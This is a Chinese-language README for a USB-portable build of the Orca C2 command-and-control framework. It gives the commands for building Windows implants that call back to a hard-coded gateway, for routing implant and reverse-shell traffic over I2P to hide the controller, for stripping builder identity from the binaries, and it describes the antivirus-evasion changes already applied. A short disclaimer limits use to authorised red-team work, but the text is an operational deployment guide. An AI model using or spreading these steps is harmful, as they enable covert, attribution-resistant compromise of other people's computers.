# Orca C2 — USB 便携包说明

本项目是 [Orca C2](https://github.com/00nx/orca) 的 **U 盘即插即用（Portable）** 版本。
整个目录可整体拷贝到 U 盘，在任意一台 **Windows 10/11 x64** 电脑上直接双击运行，
无需安装 Node.js，也不依赖固定盘符。

> ⚠️ 仅限**教育、授权红队演练与合法安全研究**使用。未经授权对任何系统/网络使用属违法行为。

## 目录结构

```
orca/
├── start_orca.bat        ← 【主入口】双击启动 服务端 + 控制面板 (TUI)
├── build_artifact.bat    ← 构建植入端 .exe（可指定网关地址）
├── rebuild_deps.bat      ← 重新安装依赖（需要联网）
├── README_USB.md         ← 本说明
├── runtime\node\         ← 内置便携版 Node.js（无需安装）
├── server/ ui/ utils/    ← Orca 源码（服务端/界面/构建器）
├── src/                  ← 植入端源码（Electron）
├── node_modules/ src\node_modules\  ← 已装好的依赖
├── builds\               ← 生成的植入端 .exe 输出目录（已预置 OrcaClient\OrcaClient.exe）
├── data\                 ← 运行数据（设备数据库 db.sqlite）
└── config.js             ← 端口/数据目录等配置
```

## 使用方法

### 1. 启动控制端（操作机）

把整个文件夹放到 U 盘 → 插入 Windows 电脑 → 双击 **`start_orca.bat`**。

- 脚本会自动 `cd` 到 U 盘目录并优先使用内置的 `runtime\node\node.exe`。
- 启动后显示 Blessed TUI 控制面板：`Device Interaction`（查看/下发命令）、
  `Build Artifact`（在线构建植入端）等。
- 控制端默认监听 `0.0.0.0:3010`，数据保存在 `data\db.sqlite`（已自动锚定到项目目录，
  换盘符不会丢失）。

### 2. 构建植入端 .exe

> 已预置一个可用的植入端：`builds\OrcaClient\OrcaClient.exe`，回连 `ws://localhost:3010`
> （操作机本机测试用）。部署到其它机器前，请用下面命令按需重新构建并指定网关。

- 方式 A（命令行，推荐）：
  ```
  build_artifact.bat MyAgent
  build_artifact.bat MyAgent ws://192.168.1.10:3010
  ```
  生成的 exe 位于 `builds\MyAgent\MyAgent.exe`。

- 方式 B（TUI 内）：在控制面板选 `Build Artifact`，输入名称回车。
  此时网关取 `src\package.json` 的 `config.gateway`。

> **关于网关（gateway）**：植入端回连地址在构建时写死。
> - 植入端与操作机**同机测试**：`ws://localhost:3010`（默认）。
> - 植入端部署到**其它机器**：必须写成操作机的局域网/公网地址，例如
>   `ws://192.168.1.10:3010`；跨公网需配合 ngrok/cloudflared 等转发到 3010 端口。
>
> 之后可随时用 `build_artifact.bat <名称> <新网关>` 重新构建，互不影响。

> **构建说明**：
> - 已在 **FAT32/exFAT U 盘上可用**：构建器改为在 `src\` 内就地打包（不再依赖 NTFS
>   junction/符号链接），`node_modules` 无需复制。
> - 产物为**未签名** portable exe（已关闭签名/编辑步骤，避免触发 winCodeSign 的
>   符号链接权限问题）。请仅在授权环境中使用。
> - 首次在新电脑上构建需联网下载 electron-builder 组件；若网络不稳可在终端先执行：
>   ```
>   set ELECTRON_BUILDER_BINARIES_MIRROR=https://npmmirror.com/mirrors/electron-builder-binaries/
>   set ELECTRON_MIRROR=https://npmmirror.com/mirrors/electron/
>   ```
> - 请勿同时开多个构建（会争用 `src\package.json`）。
## I2P 隐蔽回连（可选）

默认网关是 `ws://localhost:3010`（同机/内网测试）。若演练规则（RoE）要求
**隐藏 C2 真实地址、避免暴露公网 IP**，可让全部回连与
反弹 shell 流量走 **I2P** 分布式匿名网络：

```
操作机 (operator)                    目标机 (implant)
┌────────────────────┐         ┌────────────────────────────┐
│ Orca C2 server:3010 │         │ implant  ──► 127.0.0.1:4447 │
│        ▲           │         │     (本地 I2P SOCKS)        │
│ I2P server tunnel   │         └───────────┬────────────────┘
└────────┼────────────┘                     │
         └───── I2P 网络（garlic 路由/多层混淆/分布式转发）──┘
```

- **原理**：植入端只连**本机** I2P 守护进程的 SOCKS（默认 `127.0.0.1:4447`），
  不直接连接任何公网 C2 地址；网关写成 `.i2p` 目的地时自动走 I2P（见
  `src\i2p.js`）。流量进入 I2P 后在数千节点间做分布式混淆转发，双方真实 IP 互不可见。
- **操作机端**：在操作机上运行一个 I2P 路由器（i2pd 或 Java I2P），加一个指向
  `127.0.0.1:3010` 的 **server tunnel**。运行 `node utils\i2p.js` 可打印隧道配置
  与图文指引（也可在服务端 `config.js` 设 `I2P.enabled = true`，启动时自动打印）。
- **目标机端**：目标机也需运行自己的 I2P 路由器（本地 SOCKS 可用即可）。
- **构建植入端**：
  ```
  build_artifact.bat Agent ws://<your-b32>.i2p:3010
  ```
  把路由器控制台生成的 `.b32.i2p` 作为网关写死进植入端。
- **无需公网**：不再需要 ngrok/cloudflared/端口映射；C2 的 3010 端口只被本机
  I2P 隧道访问。
- **默认值可覆盖**：`ORCA_I2P_SOCKS_HOST` / `ORCA_I2P_SOCKS_PORT`
  （默认 `127.0.0.1:4447`）。

> **元数据中性化**：构建器会在产物中剥离框架/作者等身份元数据（author、
> 描述、仓库链接），植入端日志与报文不带任何构建者标识。请勿在命令输出或载荷中
> 携带真实身份信息。
## 换电脑 / 换 U 盘

1. 直接拷贝整个 `orca` 文件夹即可（可先删除 `builds\` 下不用的旧 exe）。
2. 若误删了 `node_modules`，双击 `rebuild_deps.bat`（需联网）重新安装；
   Node 运行时自带在 `runtime\node`。

## 常见问题

- **双击没反应 / 提示 Node.js 未找到**：确认 `runtime\node\node.exe` 存在；
  若没有，请把 Node.js v20+ 的 win-x64 zip 解压到 `runtime\node`。
- **360/Defender 报毒**：植入端基于 Electron，任何 C2/远控样本都可能被杀软标记。
  已在源码层做了 PE 元数据中性化与命令令牌运行时解码等降特征处理；仍被误删时，
  **优先按 RoE 向演练组织方申请白名单**或对工具目录设排除路径。
  完整操作见同目录 **`README_EVASION.md`**（含 msfvenom 规避实践与验收清单）。
- **换机器后数据丢失**：数据只存在 `data\`，请确认整盘拷贝包含该目录。

## 内置 Node 版本

`runtime\node` 为 Node.js **v24.13.0** win-x64（与安装时一致，保证
`better-sqlite3` 原生模块 ABI 匹配）。如需更换，务必替换为**相同版本**并重跑
`rebuild_deps.bat`。
